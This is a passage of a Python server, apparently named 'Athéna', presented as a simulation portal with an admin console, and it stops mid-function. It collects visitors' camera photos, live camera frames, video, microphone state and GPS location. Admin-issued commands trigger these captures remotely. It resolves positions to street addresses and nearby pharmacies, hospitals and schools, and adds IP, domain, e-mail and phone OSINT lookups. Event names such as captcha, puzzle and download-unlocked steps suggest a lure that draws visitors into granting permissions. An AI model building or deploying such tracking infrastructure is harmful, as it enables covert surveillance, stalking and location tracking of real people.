#!/usr/bin/env python3
"""
Serveur Athéna — portail de simulation et centre de supervision — version production (Render).

Corrections majeures par rapport à la version initiale :
- /api/admin/login et /api/admin/logout ne dépendent PLUS du cookie labkey
  (sinon impossible de se connecter depuis un nouvel onglet).
- Les routes visiteur (/api/log, /api/capture, /api/geo, /api/live/frame,
  /api/video/*) acceptent la clé en cookie, en query string OU dans le body JSON.
- /api/commands est protégé par la même logique (cookie ou ?key=).
- REVISION est initialisé au nombre de lignes existantes au démarrage.
- SSE en mode delta : on n'envoie que les nouveaux événements.
- Cookies Secure + SameSite=None en production (HTTPS Render).
- Port lu depuis $PORT (Render l'injecte automatiquement).
- Enrichissement geo plus rapide (POI limités, timeout court, cache).
- Gestion propre des erreurs de connexion client (SSE, MJPEG, WebM).
"""

import argparse
import base64
import binascii
import hmac
import ipaddress
import io
import json
import os
import queue
import re
import secrets
import sys
import threading
import time
import zipfile
from datetime import datetime, timezone

import phonenumbers
import phonenumbers.carrier
import psycopg
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from PIL import Image, ExifTags
from urllib.parse import parse_qs, quote, urlencode, urlparse
from urllib.request import Request, urlopen

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

ROOT = Path(__file__).resolve().parent

# Render injecte $PORT ; en local on garde 8000 par défaut.
PORT = int(os.environ.get("PORT", "8000"))
HOST = os.environ.get("HOST", "0.0.0.0")

# Détection production : Render définit RENDER=true.
IS_PROD = os.environ.get("RENDER", "").lower() in ("1", "true", "yes") \
    or os.environ.get("ENV", "").lower() == "production"

# Cookies : en prod (HTTPS) on met Secure + SameSite=None pour compat cross-site.
COOKIE_SECURE = "; Secure" if IS_PROD else ""
COOKIE_SAMESITE = "; SameSite=None" if IS_PROD else "; SameSite=Lax"

# Aucun secret en dur : en production, Render injecte LAB_KEY et ADMIN_PASSWORD.
# En local, des valeurs temporaires sont générées à chaque démarrage.
LAB_KEY_FROM_ENV = bool(os.environ.get("LAB_KEY", "").strip())
ADMIN_PASSWORD_FROM_ENV = bool(os.environ.get("ADMIN_PASSWORD", ""))
ACCESS_KEY = os.environ.get("LAB_KEY", "").strip() or secrets.token_urlsafe(24)
ADMIN_USER = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD") or secrets.token_urlsafe(24)
ADMIN_SESSION_TTL = 3600  # secondes

if IS_PROD and (not LAB_KEY_FROM_ENV or not ADMIN_PASSWORD_FROM_ENV):
    raise SystemExit(
        "Configuration incomplète : LAB_KEY et ADMIN_PASSWORD doivent être "
        "définis dans l'environnement en production."
    )

# Persistance : si DATABASE_URL est défini, événements et photos vont en Postgres.
# Sinon, on garde le comportement historique (fichiers locaux), utile en dev.
DATABASE_URL = os.environ.get("DATABASE_URL", "").strip()
USE_DB = bool(DATABASE_URL)

ADMIN_SESSIONS: dict[str, float] = {}
ADMIN_SESSIONS_LOCK = threading.Lock()

LOG_FILE = ROOT / "events.jsonl"
CAPTURE_DIR = ROOT / "captures"
CAPTURE_DIR.mkdir(exist_ok=True)
VIDEO_DIR = ROOT / "videos"
VIDEO_DIR.mkdir(exist_ok=True)

# Nominatim désactivable pour éviter le rate-limit en prod.
GEO_LOOKUP = os.environ.get("LAB_GEO_LOOKUP", "1") != "0"

# ---------------------------------------------------------------------------
# Constantes
# ---------------------------------------------------------------------------

ALLOWED_FIELDS = {
    "sessionId", "event", "reason", "code", "file", "ts",
    "userAgent", "language", "timezone", "screen", "platform",
    "browser", "os", "cores", "memory", "dpr", "touch", "vendor",
    "lat", "lon", "accuracy",
    "country", "countryCode", "region", "department", "city", "commune",
    "district", "postcode", "road", "displayName", "pois", "error",
    "codec", "duration", "bytes",
    "command", "commandId", "label",
}

ALLOWED_EVENTS = {
    "page_opened", "device_info",
    "consent_accepted", "consent_refused",
    "camera_granted", "camera_denied", "camera_unavailable",
    "geo_granted", "geo_denied", "geo_unavailable",
    "photo_captured", "photo_failed", "geo_captured", "geo_failed",
    "geo_enriched", "geo_enrich_failed",
    "puzzle_1_solved", "puzzle_2_solved",
    "captcha_passed",
    "verification_started", "verification_finished",
    "download_unlocked", "download_clicked", "native_viewer_open_requested",
    "video_started", "video_saved", "video_failed", "video_unavailable",
    "mic_granted", "mic_denied", "mic_unavailable",
    "admin_command_sent", "admin_command_delivered",
}

DENIED_REL = {"events.jsonl", "captures", "videos"}
DENIED_PREFIXES = ("captures/", "videos/", "__pycache__/")
DENIED_SUFFIXES = (".py", ".pyc", ".exe")

CONTENT_TYPES = {
    ".html": "text/html; charset=utf-8",
    ".pdf": "application/pdf",
    ".css": "text/css; charset=utf-8",
    ".js": "application/javascript; charset=utf-8",
    ".md": "text/markdown; charset=utf-8",
    ".jpg": "image/jpeg",
    ".jpeg": "image/jpeg",
    ".png": "image/png",
    ".webm": "video/webm",
}

VALID_COMMANDS = {"camera", "geo", "audio"}

# ---------------------------------------------------------------------------
# État global (protégé par des verrous)
# ---------------------------------------------------------------------------

REVISION = 0
REVISION_LOCK = threading.Lock()
LOG_LOCK = threading.Lock()
VIDEO_LOCK = threading.Lock()

COMMANDS: dict[str, list[dict]] = {}
COMMANDS_LOCK = threading.Lock()

GEO_CACHE: dict[str, dict] = {}
GEO_CACHE_LOCK = threading.Lock()
GEO_RATE_LOCK = threading.Lock()
LAST_NOMINATIM = 0.0

LIVE_FRAMES: dict[str, bytes] = {}
LIVE_SUBSCRIBERS: dict[str, set] = {}
LIVE_LOCK = threading.Lock()

# Enrichissement OSINT (cache journalier, sans clé d'API).
OSINT_IP_CACHE: dict[str, tuple[float, dict]] = {}
OSINT_QUERY_CACHE: dict[str, tuple[float, dict]] = {}
OSINT_CACHE_LOCK = threading.Lock()
OSINT_TTL = 86400
OSINT_STORE_LOCK = threading.Lock()
OSINT_STORE_FILE = ROOT / "osint_store.json"

MAIL_PROVIDERS = {
    "gmail.com": "Google / Gmail", "googlemail.com": "Google / Gmail",
    "outlook.com": "Microsoft / Outlook", "hotmail.com": "Microsoft / Hotmail",
    "hotmail.fr": "Microsoft / Hotmail", "live.com": "Microsoft / Live",
    "live.fr": "Microsoft / Live", "msn.com": "Microsoft / MSN",
    "yahoo.com": "Yahoo", "yahoo.fr": "Yahoo", "yahoo.co.uk": "Yahoo",
    "icloud.com": "Apple / iCloud", "me.com": "Apple / MobileMe",
    "aol.com": "AOL", "protonmail.com": "Proton Mail", "proton.me": "Proton Mail",
    "gmx.com": "GMX", "gmx.fr": "GMX", "orange.fr": "Orange",
    "wanadoo.fr": "Orange / Wanadoo", "free.fr": "Free", "laposte.net": "La Poste",
    "yandex.com": "Yandex", "yandex.ru": "Yandex", "mail.ru": "Mail.ru",
    "zoho.com": "Zoho Mail", "tutanota.com": "Tuta Mail", "hush.com": "Hushmail",
}
DISPOSABLE_MAIL_DOMAINS = {
    "mailinator.com", "10minutemail.com", "guerrillamail.com", "yopmail.com",
    "trashmail.com", "throwawaymail.com", "dispostable.com", "getairmail.com",
    "tempmail.com", "tempmail.net", "sharklasers.com", "spam4.me",
}

POI_PHRASES = {
    "pharmacy": "Pharmacie",
    "hospital": "Hôpital",
    "supermarket": "Supermarché",
    "bakery": "Boulangerie",
    "restaurant": "Restaurant",
    "bank": "Banque",
    "post office": "Poste",
    "school": "École",
}

# ---------------------------------------------------------------------------
# Utilitaires
# ---------------------------------------------------------------------------

def safe_session_id(sid: str) -> str:
    return re.sub(r"[^A-Za-z0-9_-]", "_", sid)[:64]


def queue_command(session_id: str, kind: str) -> dict:
    command = {"id": secrets.token_urlsafe(8), "type": kind, "at": time.time()}
    with COMMANDS_LOCK:
        q = COMMANDS.setdefault(session_id, [])
        q.append(command)
        COMMANDS[session_id] = [c for c in q if time.time() - c["at"] < 300][-20:]
    return command


def pop_commands(session_id: str) -> list[dict]:
    with COMMANDS_LOCK:
        commands = COMMANDS.pop(session_id, [])
    return [c for c in commands if time.time() - c["at"] < 300]


def live_publish(session_id: str, frame: bytes) -> None:
    with LIVE_LOCK:
        LIVE_FRAMES[session_id] = frame
        subscribers = list(LIVE_SUBSCRIBERS.get(session_id, ()))
    for sub in subscribers:
        try:
            sub.put_nowait(frame)
        except queue.Full:
            try:
                sub.get_nowait()
            except queue.Empty:
                pass
            try:
                sub.put_nowait(frame)
            except queue.Full:
                pass


def live_subscribe(session_id: str) -> queue.Queue:
    sub: queue.Queue = queue.Queue(maxsize=4)
    with LIVE_LOCK:
        LIVE_SUBSCRIBERS.setdefault(session_id, set()).add(sub)
    return sub


def live_unsubscribe(session_id: str, sub: queue.Queue) -> None:
    with LIVE_LOCK:
        subs = LIVE_SUBSCRIBERS.get(session_id)
        if subs is None:
            return
        subs.discard(sub)
        if not subs:
            LIVE_SUBSCRIBERS.pop(session_id, None)


def live_last_frame(session_id: str) -> bytes | None:
    with LIVE_LOCK:
        return LIVE_FRAMES.get(session_id)


# ---------------------------------------------------------------------------
# Persistance PostgreSQL (événements + photos)
# ---------------------------------------------------------------------------

DB_SCHEMA = """
CREATE TABLE IF NOT EXISTS events (
    id BIGSERIAL PRIMARY KEY,
    data JSONB NOT NULL,
    session_id TEXT,
    event TEXT,
    server_ts TIMESTAMPTZ,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE INDEX IF NOT EXISTS idx_events_session ON events (session_id);
CREATE INDEX IF NOT EXISTS idx_events_event ON events (event);
CREATE TABLE IF NOT EXISTS captures (
    name TEXT PRIMARY KEY,
    data BYTEA NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
-- Dossiers d'enquête OSINT (données textuelles en JSONB, preuves binaires en BYTEA).
CREATE TABLE IF NOT EXISTS osint_cases (
    id BIGSERIAL PRIMARY KEY,
    data JSONB NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE TABLE IF NOT EXISTS osint_case_items (
    id BIGSERIAL PRIMARY KEY,
    case_id BIGINT NOT NULL REFERENCES osint_cases(id) ON DELETE CASCADE,
    kind TEXT NOT NULL,
    data JSONB NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE INDEX IF NOT EXISTS idx_osint_items_case ON osint_case_items (case_id);
CREATE TABLE IF NOT EXISTS osint_case_media (
    id BIGSERIAL PRIMARY KEY,
    case_id BIGINT NOT NULL REFERENCES osint_cases(id) ON DELETE CASCADE,
    name TEXT NOT NULL,
    content_type TEXT NOT NULL,
    data BYTEA NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE INDEX IF NOT EXISTS idx_osint_media_case ON osint_case_media (case_id);
CREATE TABLE IF NOT EXISTS osint_history (
    id BIGSERIAL PRIMARY KEY,
    data JSONB NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
-- Graphes d'enquête créés par l'administrateur (structure JSONB, sans binary).
CREATE TABLE IF NOT EXISTS osint_graphs (
    id BIGSERIAL PRIMARY KEY,
    data JSONB NOT NULL,
    created_at TIMESTAMPTZ NOT NULL DEFAULT now(),
    updated_at TIMESTAMPTZ NOT NULL DEFAULT now()
);
"""


def db_connect():
    """Nouvelle connexion courte : simple et sûre avec ThreadingHTTPServer."""
    return psycopg.connect(DATABASE_URL, autocommit=True, connect_timeout=10,
                           prepare_threshold=None)


def parse_ts(value) -> datetime | None:
    try:
        return datetime.fromisoformat(str(value).replace("Z", "+00:00"))
    except (TypeError, ValueError):
        return None


def init_db() -> None:
    """Crée le schéma et importe les anciennes données locales si la base est vide."""
    if not USE_DB:
        return
    with db_connect() as conn:
        with conn.cursor() as cur:
            cur.execute(DB_SCHEMA)

    # Migration des événements déjà présents dans events.jsonl.
    legacy = read_file_events()
    if legacy:
        with db_connect() as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT COUNT(*) FROM events")
                if cur.fetchone()[0] == 0:
                    for entry in legacy:
                        cur.execute(
                            "INSERT INTO events (data, session_id, event, server_ts) "
                            "VALUES (%s, %s, %s, %s)",
                            (json.dumps(entry, ensure_ascii=False),
                             str(entry.get("sessionId", ""))[:128],
                             str(entry.get("event", ""))[:80],
                             parse_ts(entry.get("server_ts")))
                        )
                    print(f"[db] {len(legacy)} événement(s) importé(s) depuis events.jsonl")

    # Migration des photos déjà présentes dans captures/.
    if CAPTURE_DIR.is_dir():
        migrated = 0
        with db_connect() as conn:
            with conn.cursor() as cur:
                for image in CAPTURE_DIR.glob("*.jpg"):
                    cur.execute(
                        "INSERT INTO captures (name, data) VALUES (%s, %s) "
                        "ON CONFLICT (name) DO NOTHING",
                        (image.name, image.read_bytes())
                    )
                    migrated += 1
        if migrated:
            print(f"[db] {migrated} photo(s) importée(s) depuis captures/")


def db_get_capture(name: str) -> bytes | None:
    """Lit une photo depuis Postgres (mode DB uniquement)."""
    if not USE_DB:
        return None
    try:
        with db_connect() as conn:
            with conn.cursor() as cur:
                cur.execute("SELECT data FROM captures WHERE name = %s", (name,))
                row = cur.fetchone()
                return bytes(row[0]) if row else None
    except Exception as exc:
        print(f"[db] impossible de lire la photo {name} : {exc}", file=sys.stderr)
        return None


def db_list_captures(prefix: str) -> list[tuple[str, bytes]]:
    """Liste les photos dont le nom commence par prefix, sans joker LIKE."""
    if not USE_DB:
        return []
    try:
        with db_connect() as conn:
            with conn.cursor() as cur:
                cur.execute(
                    "SELECT name, data FROM captures WHERE starts_with(name, %s) "
                    "ORDER BY name",
                    (prefix,)
                )
                return [(row[0], bytes(row[1])) for row in cur.fetchall()]
    except Exception as exc:
        print(f"[db] impossible de lister les photos : {exc}", file=sys.stderr)
        return []


def delete_events(*, session_id: str | None = None, file: str | None = None,
                  all_events: bool = False) -> int:
    """Supprime des événements en Postgres ou dans events.jsonl."""
    global REVISION
    deleted = 0
    with LOG_LOCK:
        if USE_DB:
            try:
                with db_connect() as conn:
                    with conn.cursor() as cur:
                        if all_events:
                            cur.execute("DELETE FROM events")
                        elif session_id is not None:
                            cur.execute(
                                "DELETE FROM events WHERE session_id = %s",
                                (session_id[:128],)
                            )
                        elif file is not None:
                            cur.execute(
                                "DELETE FROM events WHERE data->>'file' = %s",
                                (file,)
                            )
                        deleted = cur.rowcount
            except Exception as exc:
                print(f"[db] impossible de supprimer des événements : {exc}",
                      file=sys.stderr)
                return 0
        else:
            entries = read_file_events()
            if all_events:
                kept = []
            elif session_id is not None:
                kept = [e for e in entries if e.get("sessionId") != session_id]
            elif file is not None:
                kept = [e for e in entries if e.get("file") != file]
            else:
                kept = entries
            deleted = len(entries) - len(kept)
            try:
                LOG_FILE.write_text(
                    "".join(json.dumps(e, ensure_ascii=False) + "\n" for e in kept),
                    encoding="utf-8"
                )
            except OSError as exc:
                print(f"[log] impossible de réécrire events.jsonl : {exc}",
                      file=sys.stderr)
                return 0
    with REVISION_LOCK:
        REVISION += 1
    return deleted


def delete_capture(name: str) -> bool:
    """Supprime une photo et ses événements associés."""
    if not re.fullmatch(r"[A-Za-z0-9_-]+\.jpg", name):
        return False
    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute("DELETE FROM captures WHERE name = %s", (name,))
        except Exception as exc:
            print(f"[db] impossible de supprimer la photo {name} : {exc}",
                  file=sys.stderr)
            return False
    else:
        try:
            (CAPTURE_DIR / name).unlink(missing_ok=True)
        except OSError:
            return False
    delete_events(file=name)
    return True


def delete_video(name: str) -> bool:
    """Supprime une vidéo locale et ses événements associés."""
    if not re.fullmatch(r"[A-Za-z0-9_-]+\.webm", name):
        return False
    with VIDEO_LOCK:
        try:
            (VIDEO_DIR / name).unlink(missing_ok=True)
        except OSError:
            return False
    delete_events(file=name)
    return True


def delete_session_data(sid: str) -> bool:
    """Supprime une session : événements, photos, vidéo et états en mémoire."""
    if not sid:
        return False
    safe_sid = safe_session_id(sid)
    delete_events(session_id=sid)

    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute(
                        "DELETE FROM captures WHERE starts_with(name, %s)",
                        (safe_sid + "_",)
                    )
        except Exception as exc:
            print(f"[db] impossible de supprimer les photos de {sid} : {exc}",
                  file=sys.stderr)
    else:
        with LOG_LOCK:
            for image in CAPTURE_DIR.glob(safe_sid + "_*.jpg"):
                try:
                    image.unlink(missing_ok=True)
                except OSError:
                    pass

    with VIDEO_LOCK:
        try:
            (VIDEO_DIR / (safe_sid + ".webm")).unlink(missing_ok=True)
        except OSError:
            pass

    with COMMANDS_LOCK:
        COMMANDS.pop(sid, None)
    with LIVE_LOCK:
        LIVE_FRAMES.pop(sid, None)
        LIVE_SUBSCRIBERS.pop(sid, None)
    with GEO_CACHE_LOCK:
        GEO_CACHE.pop(sid, None)
    return True


def delete_all_data() -> bool:
    """Supprime toutes les données enregistrées (événements, photos, vidéos)."""
    delete_events(all_events=True)

    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute("DELETE FROM captures")
        except Exception as exc:
            print(f"[db] impossible de supprimer les photos : {exc}", file=sys.stderr)
    else:
        with LOG_LOCK:
            for image in CAPTURE_DIR.glob("*.jpg"):
                try:
                    image.unlink(missing_ok=True)
                except OSError:
                    pass

    with VIDEO_LOCK:
        for video in VIDEO_DIR.glob("*.webm"):
            try:
                video.unlink(missing_ok=True)
            except OSError:
                pass

    with COMMANDS_LOCK:
        COMMANDS.clear()
    with LIVE_LOCK:
        LIVE_FRAMES.clear()
        LIVE_SUBSCRIBERS.clear()
    with GEO_CACHE_LOCK:
        GEO_CACHE.clear()
    return True


def append_event(entry: dict) -> None:
    global REVISION
    with LOG_LOCK:
        if USE_DB:
            try:
                with db_connect() as conn:
                    with conn.cursor() as cur:
                        cur.execute(
                            "INSERT INTO events (data, session_id, event, server_ts) "
                            "VALUES (%s, %s, %s, %s)",
                            (json.dumps(entry, ensure_ascii=False),
                             str(entry.get("sessionId", ""))[:128],
                             str(entry.get("event", ""))[:80],
                             parse_ts(entry.get("server_ts")))
                        )
            except Exception as exc:
                print(f"[db] impossible d'écrire l'événement : {exc}", file=sys.stderr)
                return
        else:
            line = json.dumps(entry, ensure_ascii=False) + "\n"
            try:
                with LOG_FILE.open("a", encoding="utf-8") as f:
                    f.write(line)
            except OSError as exc:
                print(f"[log] impossible d'écrire events.jsonl : {exc}", file=sys.stderr)
                return
    with REVISION_LOCK:
        REVISION += 1


def read_file_events() -> list[dict]:
    """Lecture du journal historique (fichier local), utilisée pour la migration."""
    if not LOG_FILE.exists():
        return []
    entries = []
    try:
        content = LOG_FILE.read_text(encoding="utf-8")
    except OSError:
        return []
    for line in content.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
            if isinstance(obj, dict):
                entries.append(obj)
        except json.JSONDecodeError:
            continue
    return entries


def read_events() -> list[dict]:
    if USE_DB:
        try:
            with db_connect() as conn:
                with conn.cursor() as cur:
                    cur.execute("SELECT data FROM events ORDER BY id")
                    return [row[0] for row in cur.fetchall()]
        except Exception as exc:
            print(f"[db] impossible de lire les événements : {exc}", file=sys.stderr)
            return []
    return read_file_events()


def init_revision() -> None:
    """Initialise REVISION au nombre d'événements déjà présents."""
    global REVISION
    try:
        REVISION = len(read_events())
    except Exception:
        REVISION = 0


def stamp_for_ip(entry: dict, ip: str) -> dict:
    entry["ip"] = ip
    entry["server_ts"] = datetime.now(timezone.utc).isoformat()
    return entry


def stamp(entry: dict, handler: "Handler") -> dict:
    return stamp_for_ip(entry, handler.client_address[0])


def haversine_m(lat1: float, lon1: float, lat2: float, lon2: float) -> int:
    from math import radians, sin, cos, asin, sqrt
    p1, p2 = radians(lat1), radians(lat2)
    dp = radians(lat2 - lat1)
    dl = radians(lon2 - lon1)
    a = sin(dp / 2) ** 2 + cos(p1) * cos(p2) * sin(dl / 2) ** 2
    return int(6371000 * 2 * asin(sqrt(a)))


def throttled_json(url: str, minimum_interval: float) -> dict:
    global LAST_NOMINATIM
    with GEO_RATE_LOCK:
        wait = minimum_interval - (time.monotonic() - LAST_NOMINATIM)
        if wait > 0:
            time.sleep(wait)
        request = Request(url, headers={
            "User-Agent": "Athena/2.0 (deployed on Render; contact via site)",
            "Accept-Language": "fr",
        })
        with urlopen(request, timeout=8) as response:
            payload = json.loads(response.read().decode("utf-8"))
        LAST_NOMINATIM = time.monotonic()
    return payload


def find_nearby_pois(lat: float, lon: float) -> list[dict]:
    pois: list[dict] = []
    for phrase, label in POI_PHRASES.items():
        params = urlencode({
            "q": f"{phrase} near {lat:.5f}, {lon:.5f}",
            "format": "jsonv2",
            "limit": "2",
            "accept-language": "fr",
        })
        try:
            data = throttled_json(
                "https://nominatim.openstreetmap.org/search?" + params, 1.2
            )
        except Exception:
            continue
        if not isinstance(data, list):
            continue
        for item in data:
            try:
                plat, plon = float(item["lat"]), float(item["lon"])
            except (KeyError, TypeError, ValueError):
                continue
            distance = haversine_m(lat, lon, plat, plon)
            if distance > 1500:
                continue
            name = str(item.get("display_name", "")).split(",")[0].strip() or label
            pois.append({"label": label, "name": name, "distance": distance})
    pois.sort(key=lambda p: p["distance"])
    return pois[:8]


def lookup_place(lat: float, lon: float) -> dict:
    cache_key = f"{lat:.4f},{lon:.4f}"
    with GEO_CACHE_LOCK:
        cached = GEO_CACHE.get(cache_key)
    if cached is not None:
        return cached

    reverse_url = (
        "https://nominatim.openstreetmap.org/reverse?format=jsonv2"
        f"&lat={lat:.6f}&lon={lon:.6f}&zoom=18&addressdetails=1"
        "&accept-language=fr"
    )
    data = throttled_json(reverse_url, 1.2)
    address = data.get("address", {}) if isinstance(data, dict) else {}
    result = {
        "country": str(address.get("country", "")),
        "countryCode": str(address.get("country_code", "")).upper(),
        "region": str(address.get("state") or address.get("region") or ""),
        "department": str(address.get("county") or address.get("department") or ""),
        "city": str(address.get("city") or address.get("town") or address.get("village") or ""),
        "commune": str(address.get("municipality") or address.get("city") or
                       address.get("town") or address.get("village") or ""),
        "district": str(address.get("neighbourhood") or address.get("suburb") or
                        address.get("quarter") or address.get("district") or ""),
        "postcode": str(address.get("postcode", "")),
        "road": str(address.get("road") or address.get("pedestrian") or
                    address.get("footway") or ""),
        "displayName": str(data.get("display_name", "")) if isinstance(data, dict) else "",
        "pois": "[]",
    }

    try:
        result["pois"] = json.dumps(find_nearby_pois(lat, lon), ensure_ascii=False)
    except Exception:
        result["pois"] = "[]"

    with GEO_CACHE_LOCK:
        GEO_CACHE[cache_key] = result
    return result


def enrich_geo_async(session_id: str, lat: float, lon: float, ip: str) -> None:
    if not GEO_LOOKUP:
        return

    def worker() -> None:
        try:
            place = lookup_place(lat, lon)
            event = {"sessionId": session_id, "event": "geo_enriched"}
            event.update(place)
            append_event(stamp_for_ip(event, ip))
        except Exception as exc:
            append_event(stamp_for_ip({
                "sessionId": session_id, "event": "geo_enrich_failed",
                "error": type(exc).__name__,
            }, ip))

    threading.Thread(target=worker, daemon=True).start()


def _osint_fetch(url: str, timeout: int = 6):
    req = Request(url, headers={
        "User-Agent": "Athena-OSINT/1.0",
        "Accept": "application/json",
    })
    with urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode("utf-8", "replace"))


def osint_lookup_ip(ip: str) -> dict:
    """Enrichit une IP via des API publiques sans clé, avec cache 24 h."""
    ip = ip.strip()
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        return {"ok": False, "error": "Adresse IP invalide"}

    now = time.time()
    with OSINT_CACHE_LOCK:
        hit = OSINT_IP_CACHE.get(ip)
        if hit and now - hit[0] < OSINT_TTL:
            cached = dict(hit[1])
            cached["cached"] = True
            return cached

    result = None

    # Fournisseur principal : ipwho.is
    try:
        p = _osint_fetch("https://ipwho.is/" + quote(ip))
        if p.get("success"):
            conn = p.get("connection") or {}
            tz = p.get("timezone") or {}
            result = {
                "ok": True, "ip": ip,
                "country": p.get("country"), "countryCode": p.get("country_code"),
                "region": p.get("region"), "city": p.get("city"),
                "zip": p.get("postal"), "lat": p.get("latitude"),
                "lon": p.get("longitude"), "timezone": tz.get("id"),
                "isp": conn.get("isp"), "org": conn.get("org"),
                "as": conn.get("asn"), "mobile": bool(conn.get("mobile")),
                "hosting": bool(conn.get("hosting")), "source": "ipwho.is",
            }
    except Exception:
        pass

    # Secours : freeipapi.com
    if result is None:
        try:
            p = _osint_fetch("https://freeipapi.com/api/json/" + quote(ip))
            if p.get("ipAddress") or p.get("ip"):
                zones = p.get("timeZones") or []
                result = {
                    "ok": True, "ip": ip,
                    "country": p.get("countryName"), "countryCode": p.get("countryCode"),
                    "region": p.get("regionName"), "city": p.get("cityName"),
                    "zip": p.get("zipCode"), "lat": p.get("latitude"),
                    "lon": p.get("longitude"), "timezone": zones[0] if zones else None,
                    "isp": p.get("asnOrganization"), "org": p.get("asnOrganization"),
                    "as": p.get("asn"), "mobile": False,
                    "hosting": bool(p.get("isProxy")), "source": "freeipapi.com",
                }
        except Exception:
            pass

    # Dernier recours : ip-api.com
    if result is None:
        try:
            p = _osint_fetch("https://ip-api.com/json/" + quote(ip))
            if p.get("status") == "success":
                result = {
                    "ok": True, "ip": ip,
                    "country": p.get("country"), "countryCode": p.get("countryCode"),
                    "region": p.get("regionName"), "city": p.get("city"),
                    "zip": p.get("zip"), "lat": p.get("lat"), "lon": p.get("lon"),
                    "timezone": p.get("timezone"), "isp": p.get("isp"),
                    "org": p.get("org"), "as": p.get("as"),
                    "mobile": bool(p.get("mobile")), "hosting": bool(p.get("hosting")),
                    "source": "ip-api.com",
                }
        except Exception:
            pass

    if result is None:
        return {"ok": False, "error": "Aucun service d’enrichissement disponible"}
    result["cached"] = False
    with OSINT_CACHE_LOCK:
        OSINT_IP_CACHE[ip] = (now, result)
    return result


# ---------------------------------------------------------------------------
# OSINT technique : domaine, e-mail, téléphone, EXIF, dossiers d'enquête
# ---------------------------------------------------------------------------

DOMAIN_RE = re.compile(
    r"^(?=.{1,253}$)(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$", re.I
)
EMAIL_RE = re.compile(
    r"^[A-Za-z0-9.!#$%&'*+/=?^_`{|}~-]+@"
    r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?"
    r"(?:\.[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?)+$"
)
GPS_TAG_NAMES = {v: k for k, v in ExifTags.GPSTAGS.items()}
EXIF_INTEREST = {
    "Make", "Model", "Software", "DateTime", "DateTimeOriginal",
    "DateTimeDigitized", "Orientation", "ExposureTime", "FNumber",
    "ISOSpeedRatings", "FocalLength", "LensModel", "Artist", "Copyright",
    "ImageDescription",
}
PHONE_TYPES = {
    phonenumbers.PhoneNumberType.FIXED_LINE: "Ligne fixe",
    phonenumbers.PhoneNumberType.MOBILE: "Mobile",
    phonenumbers.PhoneNumberType.FIXED_LINE_OR_MOBILE: "Fixe ou mobile",
    phonenumbers.PhoneNumberType.TOLL_FREE: "Numéro gratuit",
    phonenumbers.PhoneNumberType.PREMIUM_RATE: "Numéro surtaxé",
    phonenumbers.PhoneNumberType.SHARED_COST: "Coût partagé",
    phonenumbers.PhoneNumberType.VOIP: "VoIP",
    phonenumbers.PhoneNumberType.PERSONAL_NUMBER: "Numéro personnel",
    phonenumbers.PhoneNumberType.PAGER: "Pager",
    phonenumbers.PhoneNumberType.UAN: "UAN",
    phonenumbers.PhoneNumberType.VOICEMAIL: "Messagerie vocale",
}
ITEM_KINDS = {"note", "link", "entity", "timeline", "search", "finding"}
GRAPH_NODE_TYPES = {
    "entity", "domain", "ip", "email", "phone", "person",
    "org", "location", "event", "evidence",
}
GRAPH_MAX_NODES = 80
GRAPH_MAX_EDGES = 160


def osint_cached(key: str, producer):
    """Met en cache uniquement les résultats réussis, 24 h."""
    now = time.time()
    with OSINT_CACHE_LOCK:
        hit = OSINT_QUERY_CACHE.get(key)
        if hit and now - hit[0] < OSINT_TTL:
            out = dict(hit[1])
            out["cached"] = True
            return out
    result = producer()
    if result.get("ok"):
        result["cached"] = False
        with OSINT_CACHE_LOCK:
            OSINT_QUERY_CACHE[key] = (now, result)
    return result


def _rdap_summary(payload: dict) -> dict:
    registrar = None
    for entity in payload.get("entities") or []:
        if "registrar" not in (entity.get("roles") or []):
            continue
        vcard = entity.get("vcardArray")
        if isinstance(vcard, list) and len(vcard) > 1:
            for item in vcard[1]:
                if isinstance(item, list) and item[0] == "fn":
                    registrar = item[-1]
                    break
        if registrar:
            break
    dates = {}
    for event in payload.get("events") or []:
        action = event.get("eventAction")
        if action in ("registration", "expiration", "last changed"):
            dates[action] = event.get("eventDate")
    nameservers = sorted({
        str(ns.get("ldhName", "")).lower().rstrip(".")
        for ns in (payload.get("nameservers") or []) if ns.get("ldhName")
    })
    return {
        "registrar": registrar,
        "registered": dates.get("registration"),
        "updated": dates.get("last changed"),
        "expires": dates.get("expiration"),
        "nameservers": nameservers,
        "status": [str(s) for s in (payload.get("status") or [])],
    }


def _dns_records(domain: str, rtype: str, timeout: int = 6) -> list[str]:
    url = "https://dns.google/resolve?" + urlencode({"name": domain, "type": rtype})
    payload = _osint_fetch(url, timeout=timeout)
    out = []
    for answer in payload.get("Answer") or []:
        value = str(answer.get("data", "")).rstrip(".")
        if rtype == "MX":
            parts = value.split(None, 1)
            if len(parts) != 2 or not parts[1].strip():
                continue  # MX nul (ex. "0 ") : pas de serveur de messagerie.
            value = parts[0] + " " + parts[1].strip()
        if value and value not in out:
            out.append(value)
    return out[:20]


COMMON_SUBDOMAIN_LABELS = (
    "www", "mail", "api", "dev", "app", "m", "ftp", "cdn",
)


def _common_subdomains(domain: str) -> list[str]:
    """Repli léger : sonde quelques noms courants via DNS public."""
    found = []
    for label in COMMON_SUBDOMAIN_LABELS:
